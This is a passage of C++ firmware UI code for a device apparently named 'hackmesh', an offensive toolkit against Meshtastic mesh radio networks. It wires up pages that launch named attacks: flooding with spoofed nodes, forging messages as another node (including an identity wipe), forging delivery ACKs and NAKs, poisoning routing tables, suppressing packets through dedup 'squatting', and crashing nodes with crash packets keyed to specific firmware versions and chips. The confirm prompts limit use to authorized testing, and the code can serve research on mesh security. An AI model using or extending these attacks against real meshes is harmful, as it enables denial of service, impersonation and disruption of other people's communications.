  // to enter edit, rotate to change, press to commit).
  lv_obj_t *bl = lv_label_create(card);
  lv_label_set_text(bl, "\U0001F506 Brightness");
  lv_obj_t *bri = lv_slider_create(card);
  lv_slider_set_range(bri, 5, 255);
  lv_slider_set_value(bri, s_brightness, LV_ANIM_OFF);
  lv_obj_set_width(bri, LV_PCT(100));
  lv_obj_add_event_cb(bri, brightSliderCb, LV_EVENT_VALUE_CHANGED, NULL);
  lv_obj_add_flag(bri, LV_OBJ_FLAG_SCROLL_ON_FOCUS);
  lv_group_add_obj(s_modalGroup, bri);
  lv_obj_t *vl = lv_label_create(card);
  lv_label_set_text(vl, "\U0001F50A Volume");
  lv_obj_t *vol = lv_slider_create(card);
  lv_slider_set_range(vol, 1, 100);
  lv_slider_set_value(vol, audioVolume(), LV_ANIM_OFF);
  lv_obj_set_width(vol, LV_PCT(100));
  lv_obj_add_event_cb(vol, volSliderCb, LV_EVENT_VALUE_CHANGED, NULL);
  lv_obj_add_flag(vol, LV_OBJ_FLAG_SCROLL_ON_FOCUS);
  lv_group_add_obj(s_modalGroup, vol);
  modalBtn(card, LV_SYMBOL_CLOSE " Close", modalCancelCb);
  if (s_encIndev) lv_indev_set_group(s_encIndev, s_modalGroup);
  if (s_kbIndev) lv_indev_set_group(s_kbIndev, s_modalGroup);
  lv_group_focus_obj(ttl);
}
static lv_obj_t *numField(lv_obj_t *parent, const char *label, const char *val) {
  fieldLabel(parent, label);
  lv_obj_t *t = lv_textarea_create(parent);
  lv_textarea_set_one_line(t, true);
  lv_textarea_set_accepted_chars(t, "0123456789");
  lv_textarea_set_text(t, val);
  fullWidth(t);
  focusable(t);
  return t;
}
static lv_obj_t *txtField(lv_obj_t *parent, const char *label, const char *val) {
  fieldLabel(parent, label);
  lv_obj_t *t = lv_textarea_create(parent);
  lv_textarea_set_one_line(t, true);
  lv_textarea_set_text(t, val);
  fullWidth(t);
  focusable(t);
  return t;
}
// Advanced-only field: identical, but in Simplified mode (default) the label and
// input are hidden (LVGL skips hidden objects in layout + focus) — the channel
// dropdown above still prefills this field and Apply still reads it. Used for the
// raw channel hash / key on attack + tool pages.
static lv_obj_t *txtFieldAdv(lv_obj_t *parent, const char *label, const char *val) {
  lv_obj_t *lbl = fieldLabel(parent, label);
  lv_obj_t *t = lv_textarea_create(parent);
  lv_textarea_set_one_line(t, true);
  lv_textarea_set_text(t, val);
  fullWidth(t);
  if (s_advanced) {
    focusable(t);
  } else {
    lv_obj_add_flag(t, LV_OBJ_FLAG_HIDDEN);
    if (lbl) lv_obj_add_flag(lbl, LV_OBJ_FLAG_HIDDEN);
  }
  return t;
}
static void blastStopCb(lv_event_t *) { cmdNodeBlast(true); }
static void blastStartConfirmed(lv_event_t *) {
  static hackmesh_NodeBlast nb;  // ~2.6 KB - keep off the 8 KB UI-task stack (reboot-on-start)
  nb = hackmesh_NodeBlast_init_zero;
  String all = lv_textarea_get_text(taBlNames);
  for (int s = 0; s < (int)all.length() && nb.names_count < 64;) {
    int c = all.indexOf(',', s);
    String one = (c < 0 ? all.substring(s) : all.substring(s, c));
    one.trim();
    if (one.length()) strlcpy(nb.names[nb.names_count++], one.c_str(), sizeof(nb.names[0]));
    if (c < 0) break;
    s = c + 1;
  }
  if (!nb.names_count) strlcpy(nb.names[nb.names_count++], "hackmesh", sizeof(nb.names[0]));
  strlcpy(nb.short_name, lv_textarea_get_text(taBlShort), sizeof(nb.short_name));
  nb.interval_ms = atoi(lv_textarea_get_text(taBlInt));
  nb.count = atoi(lv_textarea_get_text(taBlCount));
  nb.channel = (uint8_t)strtoul(lv_textarea_get_text(taBlChan), nullptr, 16);
  nb.key.size = b64decode(lv_textarea_get_text(taBlKey), nb.key.bytes, sizeof(nb.key.bytes));
  nb.want_response = lv_obj_has_state(swBlWantResp, LV_STATE_CHECKED);
  // 512 was far below hackmesh_NodeBlast_size (2698): a long 64-name list failed
  // to encode and the blast silently never started. Size to the worst case.
  // static: off the 8 KB UI-task stack (UI callbacks are single-threaded).
  static uint8_t buf[hackmesh_NodeBlast_size];
  pb_ostream_t os = pb_ostream_from_buffer(buf, sizeof(buf));
  if (pb_encode(&os, hackmesh_NodeBlast_fields, &nb)) controlPostBody(CMD_NODEBLAST, buf, os.bytes_written);
}
// Node Blast is aggressive (floods the mesh with spoofed NodeInfo) - gate it.
static void blastStartCb(lv_event_t *) {
  uint32_t h;
  if (!parseNum(lv_textarea_get_text(taBlChan), 16, &h) || h > 0xFF) {
    screenNotify("bad channel hash (hex, e.g. 0x08)", true);
    return;
  }
  if (!validKeyB64(lv_textarea_get_text(taBlKey))) {
    screenNotify("bad key (base64; 1, 16 or 32 bytes)", true);
    return;
  }
  confirmModal(LV_SYMBOL_WARNING " Start Node Blast?\nFloods the mesh with spoofed nodes. Only on a mesh you are authorized to test.",
               blastStartConfirmed);
}
// Picking a preset fills the names + short-name fields (still editable after).
static void blPresetPickCb(lv_event_t *) {
  int sel = lv_dropdown_get_selected(ddBlPreset);  // 0 = (custom) -> leave fields
  if (sel <= 0 || sel - 1 >= (int)BLAST_PRESET_COUNT) return;
  const BlastPreset &p = BLAST_PRESETS[sel - 1];
  lv_textarea_set_text(taBlNames, p.names);
  lv_textarea_set_text(taBlShort, p.shortName);
}
// Picking a stored channel prefills the blast's hash + key (from its key ref).
static void blChanPickCb(lv_event_t *) {
  int sel = lv_dropdown_get_selected(ddBlChan);  // 0 = (custom) -> leave fields
  if (sel <= 0 || sel - 1 >= (int)g_chans.channels_count) return;
  const hackmesh_Channel &c = g_chans.channels[sel - 1];
  char h[8];
  snprintf(h, sizeof(h), "0x%02X", (unsigned)c.hash);
  lv_textarea_set_text(taBlChan, h);
  char b64[48] = "";
  for (int i = 0; i < (int)g_keys.keys_count; i++)
    if (g_keys.keys[i].id == c.key_id) { b64encode(g_keys.keys[i].psk.bytes, g_keys.keys[i].psk.size, b64, sizeof(b64)); break; }
  lv_textarea_set_text(taBlKey, b64);
}
static void openBlast(lv_event_t *) {
  s_attackFocus = 0;  // "Node Blast" in Attack utils
  page = newPage("Node Blast");
  channelsGet(&g_chans);  // for the channel picker below
  keysGet(&g_keys);
  blastStatus = lv_label_create(page);  // live running/idle indicator (screenService)
  lv_label_set_text(blastStatus, "");
  fieldLabel(page, "preset (fills names + short)");
  ddBlPreset = lv_dropdown_create(page);
  { String o = "(custom)";
    for (uint8_t i = 0; i < BLAST_PRESET_COUNT; i++) { o += "\n"; o += BLAST_PRESETS[i].label; }
    lv_dropdown_set_options(ddBlPreset, o.c_str()); }
  fullWidth(ddBlPreset);
  lv_obj_add_event_cb(ddBlPreset, blPresetPickCb, LV_EVENT_VALUE_CHANGED, NULL);
  focusable(ddBlPreset);
  taBlNames = txtField(page, "names (comma-sep)", "hackmesh");
  taBlShort = txtField(page, "short name", "HAX");
  taBlInt = numField(page, "interval ms", "500");
  taBlCount = numField(page, "count (0=continuous)", "0");
  fieldLabel(page, "channel (prefills hash + key)");
  ddBlChan = lv_dropdown_create(page);
  { String o = "(custom)";
    for (int i = 0; i < (int)g_chans.channels_count; i++) { o += "\n"; o += g_chans.channels[i].name[0] ? g_chans.channels[i].name : "(unnamed)"; }
    lv_dropdown_set_options(ddBlChan, o.c_str()); }
  fullWidth(ddBlChan);
  lv_obj_add_event_cb(ddBlChan, blChanPickCb, LV_EVENT_VALUE_CHANGED, NULL);
  focusable(ddBlChan);
  taBlChan = txtFieldAdv(page, "channel hash (hex)", "0x08");
  taBlKey = txtFieldAdv(page, "key base64 (AQ==)", "AQ==");
  swBlWantResp = switchRow(page, "want response (make nodes reply)", false, nullptr);
  blastStartBtn = addBtn(page, LV_SYMBOL_PLAY " Start blast", blastStartCb);
  blastStopBtn = addBtn(page, LV_SYMBOL_STOP " Stop", blastStopCb);
  addBack(page, attackBackCb);
  lv_group_focus_obj(taBlNames);
}
// ---- Impersonate: send one spoofed text message as a picked node ------------
static void impChanPickCb(lv_event_t *) {
  int sel = lv_dropdown_get_selected(ddImpChan);  // 0 = (custom) -> leave fields
  if (sel <= 0 || sel - 1 >= (int)g_chans.channels_count) return;
  const hackmesh_Channel &c = g_chans.channels[sel - 1];
  char h[8];
  snprintf(h, sizeof(h), "0x%02X", (unsigned)c.hash);
  lv_textarea_set_text(taImpChan, h);
  char b64[48] = "";
  for (int i = 0; i < (int)g_keys.keys_count; i++)
    if (g_keys.keys[i].id == c.key_id) { b64encode(g_keys.keys[i].psk.bytes, g_keys.keys[i].psk.size, b64, sizeof(b64)); break; }
  lv_textarea_set_text(taImpKey, b64);
}
static void impSendConfirmed(lv_event_t *) {
  hackmesh_Impersonate im = hackmesh_Impersonate_init_zero;
  im.from = s_impFrom;  // 0 (no nodes) -> device picks a random spoofed id
  im.channel = (uint8_t)strtoul(lv_textarea_get_text(taImpChan), nullptr, 16);
  im.key.size = b64decode(lv_textarea_get_text(taImpKey), im.key.bytes, sizeof(im.key.bytes));
  im.nodeinfo_wipe = lv_obj_has_state(swImpWipe, LV_STATE_CHECKED);
  strlcpy(im.text, lv_textarea_get_text(taImpText), sizeof(im.text));
  uint8_t buf[300];
  pb_ostream_t os = pb_ostream_from_buffer(buf, sizeof(buf));
  if (pb_encode(&os, hackmesh_Impersonate_fields, &im)) controlPostBody(CMD_IMPERSONATE, buf, os.bytes_written);
  showMenu();
}
// Impersonate forges a message from another node - gate it behind a confirm.
static void impSendCb(lv_event_t *) {
  bool wipe = lv_obj_has_state(swImpWipe, LV_STATE_CHECKED);
  if (!wipe && !lv_textarea_get_text(taImpText)[0]) { screenNotify("enter a message first", true); return; }  // don't forge an empty text
  uint32_t h;
  if (!parseNum(lv_textarea_get_text(taImpChan), 16, &h) || h > 0xFF) {
    screenNotify("bad channel hash (hex, e.g. 0x08)", true);
    return;
  }
  if (!validKeyB64(lv_textarea_get_text(taImpKey))) {
    screenNotify("bad key (base64; 1, 16 or 32 bytes)", true);
    return;
  }
  if (wipe)
    confirmModal(LV_SYMBOL_WARNING " Identity-wipe this node?\nSends a NodeInfo AS the victim with a foreign MAC. On fw <= 2.7.4 the victim renumbers itself on next reboot — its id is abandoned.",
                 impSendConfirmed);
  else
    confirmModal(LV_SYMBOL_WARNING " Send as a spoofed node?\nTransmits a forged message onto the mesh.",
                 impSendConfirmed);
}
static void openImpersonate(lv_event_t *) {
  s_attackFocus = 1;  // "Impersonate" in Attack utils
  page = newPage("Impersonate");
  channelsGet(&g_chans);
  keysGet(&g_keys);
  nodeTypeahead(page, "spoof as node (from Node DB)", &s_impFrom, nullptr);  // node required
  fieldLabel(page, "channel (prefills hash + key)");
  ddImpChan = lv_dropdown_create(page);
  { String o = "(custom)";
    for (int i = 0; i < (int)g_chans.channels_count; i++) { o += "\n"; o += g_chans.channels[i].name[0] ? g_chans.channels[i].name : "(unnamed)"; }
    lv_dropdown_set_options(ddImpChan, o.c_str()); }
  fullWidth(ddImpChan);
  lv_obj_add_event_cb(ddImpChan, impChanPickCb, LV_EVENT_VALUE_CHANGED, NULL);
  focusable(ddImpChan);
  taImpChan = txtFieldAdv(page, "channel hash (hex)", "0x08");
  taImpKey = txtFieldAdv(page, "key base64 (AQ==)", "AQ==");
  taImpText = txtField(page, "message", "");
  swImpWipe = switchRow(page, "identity wipe (NodeInfo, fw<=2.7.4)", false, nullptr);
  addBtn(page, LV_SYMBOL_PLAY " Send", impSendCb);
  addBack(page, attackBackCb);
  lv_group_focus_obj(taImpText);
}

// ---- Ghost ACK: forge delivery confirmations (docs/routing-forgery.md) -----
// Watches for want_ack DMs and instantly answers with a forged ACK (false
// delivered ✓) or NAK (false failure) "from the recipient". The sender stops
// retransmitting and believes the state shown — the real recipient may have
// heard nothing. Sniffing needs no key (plaintext header); the forged acks
// use the channel key like everything else.
static uint32_t s_gaVictim = 0;
static lv_obj_t *ddGaChan = nullptr, *taGaChan = nullptr, *taGaKey = nullptr;
static lv_obj_t *swGaNak = nullptr;
static void cmdGhostAck(bool stop) {
  hackmesh_GhostAck ga = hackmesh_GhostAck_init_zero;
  if (stop) {
    ga.stop = true;
  } else {
    ga.mode = lv_obj_has_state(swGaNak, LV_STATE_CHECKED) ? 1 : 0;
    ga.victim = s_gaVictim;
    ga.channel = (uint8_t)strtoul(lv_textarea_get_text(taGaChan), nullptr, 16);
    ga.key.size = b64decode(lv_textarea_get_text(taGaKey), ga.key.bytes, sizeof(ga.key.bytes));
  }
  postCmd(CMD_GHOSTACK, hackmesh_GhostAck_fields, ga);
}
static void gaStopCb(lv_event_t *) {
  cmdGhostAck(true);
  if (gaStatus) {
    lv_label_set_text(gaStatus, LV_SYMBOL_STOP " idle");
    lv_obj_set_style_text_color(gaStatus, thm(C_DIM2), 0);
  }
}
static void gaStartConfirmed(lv_event_t *) {
  cmdGhostAck(false);
  if (gaStatus) {
    lv_label_set_text(gaStatus, lv_obj_has_state(swGaNak, LV_STATE_CHECKED) ? LV_SYMBOL_PLAY " NAK-ing"
                                                                          : LV_SYMBOL_PLAY " ACK-ing (false \xE2\x9C\x93)");
    lv_obj_set_style_text_color(gaStatus, thm(C_DANGER), 0);
  }
}
static void gaStartCb(lv_event_t *) {
  uint32_t h;
  if (!parseNum(lv_textarea_get_text(taGaChan), 16, &h) || h > 0xFF) {
    screenNotify("bad channel hash (hex, e.g. 0x08)", true);
    return;
  }
  if (!validKeyB64(lv_textarea_get_text(taGaKey))) {
    screenNotify("bad key (base64; 1, 16 or 32 bytes)", true);
    return;
  }
  confirmModal(LV_SYMBOL_WARNING " Start forging acks?\nEvery want_ack DM gets a forged delivery state from the \"recipient\". Only on a mesh you are authorized to test.",
               gaStartConfirmed);
}
static void openGhostAck(lv_event_t *) {
  s_attackFocus = 3;  // "Ghost ACK" in Attack utils
  page = newPage("Ghost ACK");
  channelsGet(&g_chans);
  keysGet(&g_keys);
  gaStatus = lv_label_create(page);
  lv_label_set_text(gaStatus, ghostAckRunning() ? LV_SYMBOL_PLAY " running" : LV_SYMBOL_STOP " idle");
  lv_obj_set_style_text_color(gaStatus, ghostAckRunning() ? lv_color_hex(0xff5555) : thm(C_DIM2), 0);
  NodeTA *taGa = nodeTypeahead(page, "victim (only DMs TO them; blank = all)", &s_gaVictim, "(all)");
  swGaNak = switchRow(page, "NAK mode (false failure; off = false \xE2\x9C\x93)", false, nullptr);
  fieldLabel(page, "channel (prefills hash + key)");
  ddGaChan = lv_dropdown_create(page);
  { String o = "(custom)";
    for (int i = 0; i < (int)g_chans.channels_count; i++) { o += "\n"; o += g_chans.channels[i].name[0] ? g_chans.channels[i].name : "(unnamed)"; }
    lv_dropdown_set_options(ddGaChan, o.c_str()); }
  fullWidth(ddGaChan);
  focusable(ddGaChan);
  lv_obj_add_event_cb(ddGaChan, [](lv_event_t *) {
    int sel = lv_dropdown_get_selected(ddGaChan);
    if (sel <= 0 || sel - 1 >= (int)g_chans.channels_count) return;
    const hackmesh_Channel &c = g_chans.channels[sel - 1];
    char h[8];
    snprintf(h, sizeof(h), "0x%02X", (unsigned)c.hash);
    lv_textarea_set_text(taGaChan, h);
    char b64[48] = "";
    for (int i = 0; i < (int)g_keys.keys_count; i++)
      if (g_keys.keys[i].id == c.key_id) { b64encode(g_keys.keys[i].psk.bytes, g_keys.keys[i].psk.size, b64, sizeof(b64)); break; }
    lv_textarea_set_text(taGaKey, b64);
  }, LV_EVENT_VALUE_CHANGED, NULL);
  taGaChan = txtFieldAdv(page, "channel hash (hex)", "0x08");
  taGaKey = txtFieldAdv(page, "key base64 (AQ==)", "AQ==");
  addBtn(page, LV_SYMBOL_PLAY " Start ghost", gaStartCb);
  addBtn(page, LV_SYMBOL_STOP " Stop", gaStopCb);
  addBack(page, attackBackCb);
  lv_group_focus_obj(taGa->filter);
}

// ---- Route Poison: forged traceroute responses rewrite next_hop tables ----
// (tools/routepoison, docs/routing-forgery.md). route[] = [victim, US, target]
// => every poisonable hearer routes DMs for the tail via our byte.
static lv_obj_t *taRpUs = nullptr, *taRpInt = nullptr;
static lv_obj_t *ddRpChan = nullptr, *taRpChan = nullptr, *taRpKey = nullptr;
static uint32_t s_rpVictim = 0, s_rpTarget = 0;
static void cmdRoutePoison(bool stop) {
  hackmesh_RoutePoison rp = hackmesh_RoutePoison_init_zero;
  if (stop) {
    rp.stop = true;
  } else {
    rp.us = (uint32_t)strtoul(lv_textarea_get_text(taRpUs), nullptr, 16);
    rp.victim = s_rpVictim;
    rp.target = s_rpTarget;
    rp.interval_ms = atoi(lv_textarea_get_text(taRpInt));
    rp.channel = (uint8_t)strtoul(lv_textarea_get_text(taRpChan), nullptr, 16);
    rp.key.size = b64decode(lv_textarea_get_text(taRpKey), rp.key.bytes, sizeof(rp.key.bytes));
  }
  postCmd(CMD_ROUTEPOISON, hackmesh_RoutePoison_fields, rp);
}
static void rpStopCb(lv_event_t *) {
  cmdRoutePoison(true);
  if (rpStatus) { lv_label_set_text(rpStatus, LV_SYMBOL_STOP " idle"); lv_obj_set_style_text_color(rpStatus, thm(C_DIM2), 0); }
}
static void rpStartConfirmed(lv_event_t *) {
  cmdRoutePoison(false);
  if (rpStatus) { lv_label_set_text(rpStatus, LV_SYMBOL_PLAY " poisoning"); lv_obj_set_style_text_color(rpStatus, thm(C_DANGER), 0); }
}
static void rpStartCb(lv_event_t *) {
  uint32_t h;
  if (!parseNum(lv_textarea_get_text(taRpUs), 16, nullptr)) {
    screenNotify("bad steer-to id (hex, e.g. !a1b2c3d4)", true);
    return;
  }
  if (!parseNum(lv_textarea_get_text(taRpChan), 16, &h) || h > 0xFF) {
    screenNotify("bad channel hash (hex, e.g. 0x08)", true);
    return;
  }
  if (!validKeyB64(lv_textarea_get_text(taRpKey))) {
    screenNotify("bad key (base64; 1, 16 or 32 bytes)", true);
    return;
  }
  confirmModal(LV_SYMBOL_WARNING " Poison next-hop tables?\nForged traceroutes steer DMs toward your byte (or a blackhole). Only on a mesh you are authorized to test.",
               rpStartConfirmed);
}
static void openRoutePoison(lv_event_t *) {
  s_attackFocus = 4;  // "Route Poison" in Attack utils
  page = newPage("Route Poison");
  channelsGet(&g_chans);
  keysGet(&g_keys);
  rpStatus = lv_label_create(page);
  lv_label_set_text(rpStatus, routePoisonRunning() ? LV_SYMBOL_PLAY " poisoning" : LV_SYMBOL_STOP " idle");
  lv_obj_set_style_text_color(rpStatus, routePoisonRunning() ? lv_color_hex(0xff5555) : thm(C_DIM2), 0);
  hackmesh_Identity me;
  identityGet(&me);
  char usDef[12];
  snprintf(usDef, sizeof(usDef), "%08x", (unsigned)me.id);
  taRpUs = txtField(page, "steer traffic to id hex (usually us)", usDef);
  nodeTypeahead(page, "victim whose table is poisoned (blank = any)", &s_rpVictim, "(any hearer)");
  nodeTypeahead(page, "target to steer traffic for (blank = blackhole)", &s_rpTarget, "(blackhole byte)");
  taRpInt = numField(page, "interval ms", "2000");
  fieldLabel(page, "channel (prefills hash + key)");
  ddRpChan = lv_dropdown_create(page);
  { String o = "(custom)";
    for (int i = 0; i < (int)g_chans.channels_count; i++) { o += "\n"; o += g_chans.channels[i].name[0] ? g_chans.channels[i].name : "(unnamed)"; }
    lv_dropdown_set_options(ddRpChan, o.c_str()); }
  fullWidth(ddRpChan);
  focusable(ddRpChan);
  lv_obj_add_event_cb(ddRpChan, [](lv_event_t *) {
    int sel = lv_dropdown_get_selected(ddRpChan);
    if (sel <= 0 || sel - 1 >= (int)g_chans.channels_count) return;
    const hackmesh_Channel &c = g_chans.channels[sel - 1];
    char h[8];
    snprintf(h, sizeof(h), "0x%02X", (unsigned)c.hash);
    lv_textarea_set_text(taRpChan, h);
    char b64[48] = "";
    for (int i = 0; i < (int)g_keys.keys_count; i++)
      if (g_keys.keys[i].id == c.key_id) { b64encode(g_keys.keys[i].psk.bytes, g_keys.keys[i].psk.size, b64, sizeof(b64)); break; }
    lv_textarea_set_text(taRpKey, b64);
  }, LV_EVENT_VALUE_CHANGED, NULL);
  taRpChan = txtFieldAdv(page, "channel hash (hex)", "0x08");
  taRpKey = txtFieldAdv(page, "key base64 (AQ==)", "AQ==");
  addBtn(page, LV_SYMBOL_PLAY " Start poison", rpStartCb);
  addBtn(page, LV_SYMBOL_STOP " Stop", rpStopCb);
  addBack(page, attackBackCb);
  lv_group_focus_obj(taRpUs);
}

// ---- Squat: preemptive dedup poisoning (docs/routing-forgery.md) -----------
// Re-sends every heard packet's header with a garbage payload instantly, so
// relays record (from,id) and drop the real packet as a dupe. No key needed.
static uint32_t s_sqVictim = 0;
static lv_obj_t *swSqDms = nullptr;
static void sqStopCb(lv_event_t *) {
  hackmesh_Squat sq = hackmesh_Squat_init_zero;
  sq.stop = true;
  postCmd(CMD_SQUAT, hackmesh_Squat_fields, sq);
  if (sqStatus) { lv_label_set_text(sqStatus, LV_SYMBOL_STOP " idle"); lv_obj_set_style_text_color(sqStatus, thm(C_DIM2), 0); }
}
static void sqStartConfirmed(lv_event_t *) {
  hackmesh_Squat sq = hackmesh_Squat_init_zero;
  sq.victim = s_sqVictim;
  sq.dms_only = lv_obj_has_state(swSqDms, LV_STATE_CHECKED);
  postCmd(CMD_SQUAT, hackmesh_Squat_fields, sq);
  if (sqStatus) { lv_label_set_text(sqStatus, LV_SYMBOL_PLAY " squatting"); lv_obj_set_style_text_color(sqStatus, thm(C_DANGER), 0); }
}
static void sqStartCb(lv_event_t *) {
  confirmModal(LV_SYMBOL_WARNING " Start squatting?\nSuppresses message propagation for matched packets network-wide. Only on a mesh you are authorized to test.",
               sqStartConfirmed);
}
static void openSquat(lv_event_t *) {
  s_attackFocus = 5;  // "Squat" in Attack utils
  page = newPage("Squat");
  sqStatus = lv_label_create(page);
  lv_label_set_text(sqStatus, squatRunning() ? LV_SYMBOL_PLAY " squatting" : LV_SYMBOL_STOP " idle");
  lv_obj_set_style_text_color(sqStatus, squatRunning() ? lv_color_hex(0xff5555) : thm(C_DIM2), 0);
  NodeTA *taSq = nodeTypeahead(page, "squat packets FROM (blank = all)", &s_sqVictim, "(all)");
  swSqDms = switchRow(page, "DMs only (leave broadcasts alone)", false, nullptr);
  fieldLabel(page, "relays dedup by (from,id) before decrypting;");
  fieldLabel(page, "we re-send the header first, the real packet dies as dupe.");
  addBtn(page, LV_SYMBOL_PLAY " Start squat", sqStartCb);
  addBtn(page, LV_SYMBOL_STOP " Stop", sqStopCb);
  addBack(page, attackBackCb);
  lv_group_focus_obj(taSq->filter);
}

// ---- Crash (trkill): DoS a node with known crash-causing packets ------------
static void tkChanPickCb(lv_event_t *) {
  int sel = lv_dropdown_get_selected(ddTkChan);  // 0 = (custom) -> leave fields
  if (sel <= 0 || sel - 1 >= (int)g_chans.channels_count) return;
  const hackmesh_Channel &c = g_chans.channels[sel - 1];
  char h[8];
  snprintf(h, sizeof(h), "0x%02X", (unsigned)c.hash);
  lv_textarea_set_text(taTkChan, h);
  char b64[48] = "";
  for (int i = 0; i < (int)g_keys.keys_count; i++)
    if (g_keys.keys[i].id == c.key_id) { b64encode(g_keys.keys[i].psk.bytes, g_keys.keys[i].psk.size, b64, sizeof(b64)); break; }
  lv_textarea_set_text(taTkKey, b64);
}
static void cmdTraceCrash(bool stop) {
  hackmesh_TraceCrash tc = hackmesh_TraceCrash_init_zero;
  if (stop) {
    tc.stop = true;
  } else {
    tc.target = s_tkTarget;
    tc.channel = (uint8_t)strtoul(lv_textarea_get_text(taTkChan), nullptr, 16);
    tc.key.size = b64decode(lv_textarea_get_text(taTkKey), tc.key.bytes, sizeof(tc.key.bytes));
    tc.interval_ms = atoi(lv_textarea_get_text(taTkInt));
    tc.count = atoi(lv_textarea_get_text(taTkCount));
    tc.traceroute = lv_obj_has_state(swTkTraceroute, LV_STATE_CHECKED);
    tc.routing = lv_obj_has_state(swTkRouting, LV_STATE_CHECKED);
    tc.union_overflow = lv_obj_has_state(swTkUnion, LV_STATE_CHECKED);
    tc.telemetry_float = lv_obj_has_state(swTkTel, LV_STATE_CHECKED);
    tc.pool_exhaust = lv_obj_has_state(swTkPool, LV_STATE_CHECKED);
    if (!tc.traceroute && !tc.routing && !tc.union_overflow && !tc.telemetry_float && !tc.pool_exhaust) tc.traceroute = true;  // all off = classic
  }
  postCmd(CMD_TRACECRASH, hackmesh_TraceCrash_fields, tc);
}
static void trkillStopCb(lv_event_t *) { cmdTraceCrash(true); }
static void trkillStartConfirmed(lv_event_t *) { cmdTraceCrash(false); }
// Crashes/reboots a real node - gate it hard.
static void trkillStartCb(lv_event_t *) {
  if (!s_tkTarget) { screenNotify("pick a target node from the Node DB first", true); return; }  // no victim picked
  uint32_t h;
  if (!parseNum(lv_textarea_get_text(taTkChan), 16, &h) || h > 0xFF) {
    screenNotify("bad channel hash (hex, e.g. 0x08)", true);
    return;
  }
  if (!validKeyB64(lv_textarea_get_text(taTkKey))) {
    screenNotify("bad key (base64; 1, 16 or 32 bytes)", true);
    return;
  }
  confirmModal(LV_SYMBOL_WARNING " Crash this node?\nWatchdog-reboots the target (esp. ESP32-C6) for as long as it runs. Only on a mesh you are authorized to test.",
               trkillStartConfirmed);
}
static void openTrkill(lv_event_t *) {
  s_attackFocus = 2;  // "Crash" in Attack utils
  page = newPage("Crash");
  channelsGet(&g_chans);
  keysGet(&g_keys);
  trkillStatus = lv_label_create(page);  // live running/idle indicator (screenService)
  lv_label_set_text(trkillStatus, "");
  NodeTA *taTk = nodeTypeahead(page, "target node to crash (from Node DB)", &s_tkTarget, nullptr);
  taTkInt = numField(page, "interval ms", "500");
  taTkCount = numField(page, "count (0=continuous)", "0");
  fieldLabel(page, "channel (prefills hash + key)");
  ddTkChan = lv_dropdown_create(page);
  { String o = "(custom)";
    for (int i = 0; i < (int)g_chans.channels_count; i++) { o += "\n"; o += g_chans.channels[i].name[0] ? g_chans.channels[i].name : "(unnamed)"; }
    lv_dropdown_set_options(ddTkChan, o.c_str()); }
  fullWidth(ddTkChan);
  lv_obj_add_event_cb(ddTkChan, tkChanPickCb, LV_EVENT_VALUE_CHANGED, NULL);
  focusable(ddTkChan);
  taTkChan = txtFieldAdv(page, "channel hash (hex)", "0x08");
  taTkKey = txtFieldAdv(page, "key base64 (AQ==)", "AQ==");
  fieldLabel(page, "crash vectors (alternate if several on)");
  swTkTraceroute = switchRow(page, "traceroute (%f wedge, C6)", true, nullptr);
  swTkRouting = switchRow(page, "routing assert (fw < 2025-03-16)", false, nullptr);
  swTkUnion = switchRow(page, "union overflow (fw < 2.6.2, bcast)", false, nullptr);
  swTkTel = switchRow(page, "telemetry float (nRF52 scr / C6 %f)", false, nullptr);
  swTkPool = switchRow(page, "pool exhaust (nRF52/RP2040, flood)", false, nullptr);
  trkillStartBtn = addBtn(page, LV_SYMBOL_PLAY " Start crash", trkillStartCb);
  trkillStopBtn = addBtn(page, LV_SYMBOL_STOP " Stop", trkillStopCb);
  addBack(page, attackBackCb);
  lv_group_focus_obj(taTk->filter);
}

// ---- Identity (our OWN node) ------------------------------------------------
// The device presents as a real node: an id generated on first boot (editable)
// plus long/short name. Save persists to NVS; Send NodeInfo announces us so real
// nodes list us. Also the sender identity for the chat app.
static void idSaveCb(lv_event_t *) {
  hackmesh_Identity id = hackmesh_Identity_init_zero;
  const char *ids = lv_textarea_get_text(taIdId);
  uint32_t idv = 0;
  if (ids[0] && !parseNum(ids, 16, &idv)) {  // blank = keep current; else full hex
    screenNotify("bad node id (hex, e.g. a1b2c3d4)", true);
    return;
  }
  id.id = idv;  // 0 => keep current
  strlcpy(id.long_name, lv_textarea_get_text(taIdLong), sizeof(id.long_name));
  strlcpy(id.short_name, lv_textarea_get_text(taIdShort), sizeof(id.short_name));
  postCmd(CMD_SET_IDENTITY, hackmesh_Identity_fields, id);
  showMenu();
}
static void idNodeInfoCb(lv_event_t *) {
  hackmesh_Chat ch = hackmesh_Chat_init_zero;
  ch.action = 2;      // NODEINFO
  const char *chn = "LongFast (default)";
  int sel = lv_dropdown_get_selected(ddIdChan);  // index into g_chans (loaded by openIdentity)
  if (sel >= 0 && sel < (int)g_chans.channels_count) {
    const hackmesh_Channel &c = g_chans.channels[sel];
    ch.channel = c.hash;
    chn = c.name[0] ? c.name : "(unnamed)";
    for (int i = 0; i < (int)g_keys.keys_count; i++)
      if (g_keys.keys[i].id == c.key_id) {  // announce must use the channel's PSK
        memcpy(ch.key.bytes, g_keys.keys[i].psk.bytes, g_keys.keys[i].psk.size);
        ch.key.size = g_keys.keys[i].psk.size;
        break;
      }
  } else {
    ch.channel = 0x08;  // no stored channels: fall back to default LongFast
  }
  postCmd(CMD_CHAT, hackmesh_Chat_fields, ch);
  char t[64];
  snprintf(t, sizeof(t), "NodeInfo sent on %s", chn);
  screenNotify(t, false);
}
static void idRandomCb(lv_event_t *) {
  uint32_t id = esp_random();
  if (!id || id == 0xFFFFFFFF) id ^= 0x5A5A5A5A;  // dodge the empty/broadcast ids
  char idhex[12];
  snprintf(idhex, sizeof(idhex), "%08x", (unsigned)id);
  lv_textarea_set_text(taIdId, idhex);  // fill only - Save still commits it
}
static void openIdentity(lv_event_t *) {
  s_meshFocus = 4;  // our entry in the Meshtastic settings menu
  page = newPage("Identity");
  channelsGet(&g_chans);
  keysGet(&g_keys);
  hackmesh_Identity me;
  identityGet(&me);
  char idhex[12];
  snprintf(idhex, sizeof(idhex), "%08x", (unsigned)me.id);
  taIdId = txtField(page, "node id (hex)", idhex);
  addBtn(page, LV_SYMBOL_REFRESH " Random id", idRandomCb);
  taIdLong = txtField(page, "long name", me.long_name);
  taIdShort = txtField(page, "short name", me.short_name);
  addBtn(page, LV_SYMBOL_SAVE " Save identity", idSaveCb);
  fieldLabel(page, "announce channel");
  ddIdChan = lv_dropdown_create(page);
  { String o;
    for (int i = 0; i < (int)g_chans.channels_count; i++) { if (i) o += "\n"; o += g_chans.channels[i].name[0] ? g_chans.channels[i].name : "(unnamed)"; }
